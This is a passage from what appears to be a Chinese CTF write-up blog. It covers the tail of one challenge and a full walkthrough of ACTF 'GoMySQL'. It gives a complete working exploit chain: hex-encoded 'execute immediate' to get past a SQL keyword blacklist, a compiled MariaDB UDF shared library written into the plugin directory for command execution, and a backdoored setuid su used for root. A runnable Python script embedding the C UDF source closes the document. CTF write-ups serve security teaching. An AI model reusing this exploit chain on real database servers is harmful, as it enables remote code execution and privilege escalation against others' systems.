{
  "status":"signed",
  "receiptId":"RNKPL2MYNYP80",
  "batchId":"BFJZIEOAD5E",
  ...
}
```

第九步，pulse + schedule + 取回 flag

`fulfillment epoch` TTL 很短，所以在 schedule 前立刻发：

```python
POST /api/mobile/waitlist/pulse
{"orderId":"OILQJUUU8SU"}
```

再调度：

```python
POST /api/corporate/settlement/schedule
{"batchId":"BFJZIEOAD5E"}
```

最后轮询：

```
GET /api/corporate/reconciliation/BFJZIEOAD5E
```

返回：

```python
{
  "batchId":"BFJZIEOAD5E",
  "report":{
    "batchId":"BFJZIEOAD5E",
    "ready":true,
    "reasons":[],
    "body":"Reconciliation OILQJUUU8SU waitlisted QUNURnt3SHlfYXIxX3kwdV9zbzBPMG8wT28wb19GYXMxPz8/Pz9fQzJDZnc2cnlEOTR9\n",
    "finishedAt":1778491987
  }
}
```

把后面的 base64 解码即可得到：

ACTF{wHy_ar1_y0u_so0O0o0Oo0o_Fas1?????_C2Cfw6ryD94}

# 2026.5.12 ACTF GoMySQL

访问网页，发现两个功能点。

`/draw`，你输入name，返回crc32(name)，没什么利用点

`/calc`，访问后如图：

![5](https://lunereal.1kal0vic.top/2026/04/01/%E6%AF%8F%E6%97%A5%E4%B8%80%E9%A2%98/Users\30882\Desktop\个人博客\source\images\img\每日一题\5.png)

提醒说不能用sql关键词，猜测为执行sql语句，输入version()，返回

```
version(): [49 48 46 49 49 46 49 52 45 77 97 114 105 97 68 66 45 48 43 100 101 98 49 50 117 50]
```

ascii码转化得到:`10.11.14-MariaDB-0+deb12u2`

在原本的payload基础上加上databases。

![6](https://lunereal.1kal0vic.top/2026/04/01/%E6%AF%8F%E6%97%A5%E4%B8%80%E9%A2%98/Users\30882\Desktop\个人博客\source\images\img\每日一题\6.png)

存在堆叠注入.databases返回

```python
information_schema
mysql
performance_schema
sys
testdb
```

使用十六进制可以绕过黑名单,比如想要执行`select database()`

payload:`"execute immediate 0x73656c6563742064617461626173652829"`

可以实现任意sql执行,

尝试load_file失败,猜测flag需要root权限.

接下来确定权限,执行sql语句:`show grants`

payload:`execute immediate 0x<hex(show grants)>`

得到

```sql
GRANT ALL PRIVILEGES ON *.* TO `root`@`localhost` IDENTIFIED BY PASSWORD '*BF7B173F1C146F576CC267F0BAEF5589A08404FB' WITH GRANT OPTION
GRANT PROXY ON ''@'%' TO 'root'@'localhost' WITH GRANT OPTION
```

所以接下来的思路是:

```sql
既然有：
任意 SQL
高权限 DB 用户
可以写 plugin 目录
那最直接的利用链就是：
本地编译一个 MariaDB UDF 动态库 .so
通过 SQL select 0x... into dumpfile '...' 把 .so 上传到 plugin 目录
create function ... soname 'xxx.so' 注册 UDF
通过 UDF 拿命令执行
然后提权读取/flag
```

提权的话直接su就成功提权了,因为这里的su被污染了,存在后门,在getshell后拿到su让ai分析如下:

```
/bin/su 污染分析
结论
服务器上的 /bin/su 不是正常的 util-linux su，而是一个 setuid root 的后门程序。  它被伪装成 su，但实际入口代码会直接：
setuid(0)
execve("/bin/sh", NULL, NULL)
弹出 root shell
所以前面利用链里之所以可以在 UDF 中直接执行：
execl("/bin/su", "su", "root", NULL);
并且不用输入密码就拿到 root，根本原因不是正常 PAM 认证被绕过，而是：
分析过程
1. 远程把 /bin/su 拉回本地
利用题目已有 SQL 注入 + MariaDB UDF RCE，上传一个 sys_eval UDF，在远端执行命令。
先确认 /bin/su 基本信息：
id
ls -l /bin/su
sha256sum /bin/su
md5sum /bin/su
远端得到：
uid=100(mysql) gid=101(mysql) groups=101(mysql)
-rwsr-xr-x 1 root root 72000 Nov 21  2024 /bin/su
f6dda491e85981feb1c0900f2b16f556e7aa2ca79b569b1180549cae58c22f98  /bin/su
c502c7e0aa3b6df196b8dc7111d6dab0  /bin/su
说明：
文件所有者是 root
带 suid 位
mysql 用户可以执行
随后使用：
base64 -w0 /bin/su
把远端 /bin/su 编码后拉回本地，保存为：
/mnt/c/Users/30882/Desktop/temp/remote_su
2. 静态检查发现明显异常
本地检查：
file remote_su
readelf -h remote_su
readelf -l remote_su
xxd -g 1 -l 256 remote_su
结果显示这个 ELF 很不正常：
ELF64 可执行文件
不是正常的 su 体积和布局
没有 section header
只有 1 个 program header
可执行段非常小，只有 0x9e 字节
入口点直接落在最前面的一小段 shellcode 上
这和正常的 util-linux su 完全不一样。
正常系统中的 /bin/su 通常会表现为：
动态链接
结构完整
包含多个段
带正常的解释器、符号和构建信息
而这个文件明显是人工构造的极简 ELF。
3. 入口点机器码就是后门逻辑
从文件头部提取到的关键字节如下：
31 c0 31 ff b0 69 0f 05
48 8d 3d 0f 00 00 00 31 f6 6a 3b 58 99 0f 05
31 ff 6a 3c 58 0f 05
2f 62 69 6e 2f 73 68 00
对应逻辑可还原为：
setuid(0);
execve("/bin/sh", NULL, NULL);
exit(0);
更细一点解释：
第一段：setuid(0)
31 c0                xor eax, eax
31 ff                xor edi, edi
b0 69                mov al, 0x69
0f 05                syscall
在 x86_64 Linux 下：
rax = 105 (0x69) 表示 setuid
rdi = 0 表示参数 uid=0
所以这里就是：
setuid(0);
第二段：execve("/bin/sh", NULL, NULL)
48 8d 3d 0f 00 00 00    lea rdi, [rip+0xf]
31 f6                   xor esi, esi
6a 3b                   push 0x3b
58                      pop rax
99                      cdq
0f 05                   syscall
这里：
rax = 59，即 execve
rdi 指向后面的字符串 /bin/sh
rsi = 0
rdx = 0
也就是：
execve("/bin/sh", NULL, NULL);
第三段：退出
31 ff
6a 3c
58
0f 05
对应：
exit(0);
为什么它看起来还像正常 su
在 strings remote_su 里还能看到一些关键词，例如：
pam_authenticate
pam_open_session
root
password
libpam.so.0
这说明文件后部还拼接了一些额外内容，起到“伪装”效果，让它看起来像正常的 su。
但关键点在于：
因此，尽管字符串上看起来和 PAM、认证相关，实际执行路径并不会走正常的 su 用户认证流程。
为什么前面的 UDF 提权能成功
前面 UDF 中用的是：
execl("/bin/su", "su", "root", (char*)NULL);
如果这是正常的 /bin/su，通常会：
要求输入 root 密码
进入 PAM 认证流程
没有密码就失败
但这里因为 /bin/su 已经被替换成后门，执行它时实际发生的是：
因为它本身带 suid root，启动后就是 root 权限上下文
入口代码立即执行 setuid(0)
随后直接 execve("/bin/sh")
返回的是 root shell，而不是正常 su 提示符
所以才会在 UDF 里看到：
#
然后发送：
id
cat /flag
exit
就能直接拿到：
uid=0(root) ...
ACTF{...}
最终结论
这题中的“本地提权点”不是传统提权漏洞，也不是正常 su 认证异常，而是：
因此利用链实际上是：
SQL 注入
execute immediate 0x... 绕过黑名单
上传并注册 MariaDB UDF
获得 mysql 用户代码执行
调用被污染的 /bin/su
直接起 root shell
cat /flag
样本信息
远端 /bin/su：
权限：-rwsr-xr-x
属主：root:root
大小：72000
SHA256：f6dda491e85981feb1c0900f2b16f556e7aa2ca79b569b1180549cae58c22f98
MD5：c502c7e0aa3b6df196b8dc7111d6dab0
本地保存路径：
/mnt/c/Users/30882/Desktop/temp/remote_su
```

获得flag的脚本如下:

```python
#!/usr/bin/env python3
import html
import pathlib
import re
import subprocess
import sys
import tempfile
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else 'http://web-c3e70a8df8.adworld.xctf.org.cn'
CALC = BASE.rstrip('/') + '/calc'

UDF_SRC = r'''
#define _XOPEN_SOURCE 600
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pty.h>
#include <sys/wait.h>
#include <sys/select.h>
#include <fcntl.h>

typedef char my_bool;
enum Item_result { STRING_RESULT=0, REAL_RESULT, INT_RESULT, ROW_RESULT, DECIMAL_RESULT };
typedef struct st_udf_args { unsigned int arg_count; enum Item_result *arg_type; char **args; unsigned long *lengths; char *maybe_null; } UDF_ARGS;
typedef struct st_udf_init { my_bool maybe_null; unsigned int decimals; unsigned long max_length; char *ptr; my_bool const_item; } UDF_INIT;

my_bool su_probe_init(UDF_INIT *initid, UDF_ARGS *args, char *message){
    initid->maybe_null = 1;
    initid->max_length = 65535;
    initid->ptr = NULL;
    return 0;
}

void su_probe_deinit(UDF_INIT *initid){
    if (initid->ptr) free(initid->ptr);
}

static void append_buf(char **buf, size_t *used, size_t *cap, const char *data, size_t n){
    if (*used + n + 1 > *cap) {
        size_t nc = *cap ? *cap * 2 : 4096;
        while (*used + n + 1 > nc) nc *= 2;
        char *nb = realloc(*buf, nc);
        if (!nb) return;
        *buf = nb;
        *cap = nc;
    }
    memcpy(*buf + *used, data, n);
    *used += n;
    (*buf)[*used] = 0;
}

char *su_probe(UDF_INIT *initid, UDF_ARGS *args, char *result,
               unsigned long *length, char *is_null, char *error){
    int mfd;
    pid_t pid;
    char *buf = NULL;
    size_t used = 0, cap = 0;
    char tmp[1024];

    pid = forkpty(&mfd, NULL, NULL, NULL);
    if (pid < 0) {
        *error = 1;
        return NULL;
    }
    if (pid == 0) {
        execl("/bin/su", "su", "root", (char*)NULL);
        _exit(127);
    }

    fcntl(mfd, F_SETFL, O_NONBLOCK);
    int stage = 0, status = 0;
    for (int iter = 0; iter < 150; iter++) {
        fd_set rfds;
        FD_ZERO(&rfds);
        FD_SET(mfd, &rfds);
        struct timeval tv = {0, 200000};
        int rv = select(mfd + 1, &rfds, NULL, NULL, &tv);
        if (rv > 0 && FD_ISSET(mfd, &rfds)) {
            ssize_t n = read(mfd, tmp, sizeof(tmp));
            if (n > 0) {
                append_buf(&buf, &used, &cap, tmp, (size_t)n);
                if (stage == 0) {
                    write(mfd, "\n", 1);
                    stage = 1;
                } else if (stage == 1 && strstr(buf, "# ")) {
                    write(mfd, "id\ncat /flag\nexit\n", 18);
                    stage = 2;
                }
            }
        }
        if (waitpid(pid, &status, WNOHANG) == pid) break;
    }

    close(mfd);
    waitpid(pid, &status, 0);
    if (!buf) {
        buf = calloc(1, 1);
        if (!buf) {
            *error = 1;
            return NULL;
        }
    }
    if (initid->ptr) free(initid->ptr);
    initid->ptr = buf;
    *length = (unsigned long)used;
    return initid->ptr;
}
'''

def http_post_expr(expr: str) -> str:
    data = urllib.parse.urlencode({'expression': expr}).encode()
    req = urllib.request.Request(CALC, data=data, method='POST')
    with urllib.request.urlopen(req, timeout=180) as resp:
        return resp.read().decode('utf-8', 'replace')

def parse_items(page: str):
    return [html.unescape(x) for x in re.findall(r'<li>(.*?)</li>', page, re.S)]

def decode_maybe_bytes(s: str) -> str:
    m = re.search(r'\[([0-9 ]+)\]', s)
    if m:
        try:
            return bytes(int(x) for x in m.group(1).split()).decode('utf-8', 'replace')
        except Exception:
            pass
    return s

def exec_sql(sql: str):
    expr = '1;execute immediate 0x' + sql.encode().hex()
    items = parse_items(http_post_expr(expr))
    return items

def build_udf() -> bytes:
    with tempfile.TemporaryDirectory() as td:
        src = pathlib.Path(td) / 'su_probe.c'
        so = pathlib.Path(td) / 'lib_mysqludf_suinteractive.so'
        src.write_text(UDF_SRC, encoding='ascii')
        subprocess.run(['gcc', '-shared', '-fPIC', '-O2', '-o', str(so), str(src)], check=True)
        return so.read_bytes()

def show(sql: str):
    items = exec_sql(sql)
    print(f'[*] SQL: {sql}')
    for it in items[:8]:
        print('   ', decode_maybe_bytes(it))
    return items

def main():
    print('[*] target =', BASE)

    show('select database()')
    show('show grants')
    show("show variables like 'plugin_dir'")

    so = build_udf()
    print(f'[*] built udf bytes = {len(so)}')

    steps = [
        'drop function if exists su_probe',
        "select 0x%s into dumpfile '/usr/lib/mysql/plugin/lib_mysqludf_suinteractive.so'" % so.hex(),
        "create function su_probe returns string soname 'lib_mysqludf_suinteractive.so'",
    ]
    for st in steps:
        items = exec_sql(st)
        print('[*] step:', st[:120])
        for it in items[:4]:
            print('   ', decode_maybe_bytes(it))

    items = exec_sql('select su_probe()')
    print('[*] su_probe raw items:')
    for it in items[:6]:
        d = decode_maybe_bytes(it)
        print('   ', repr(d[:500]))
        m = re.search(r'(?:ACTF|flag|FLAG|CTF)\{[^\r\n}]+\}', d)
        if m:
            print('[+] FLAG =', m.group(0))
            return

    joined = '\n'.join(decode_maybe_bytes(x) for x in items)
    m = re.search(r'(?:ACTF|flag|FLAG|CTF)\{[^\r\n}]+\}', joined)
    if m:
        print('[+] FLAG =', m.group(0))
        return

    raise SystemExit('[-] flag not found')

if __name__ == '__main__':
    main()
```
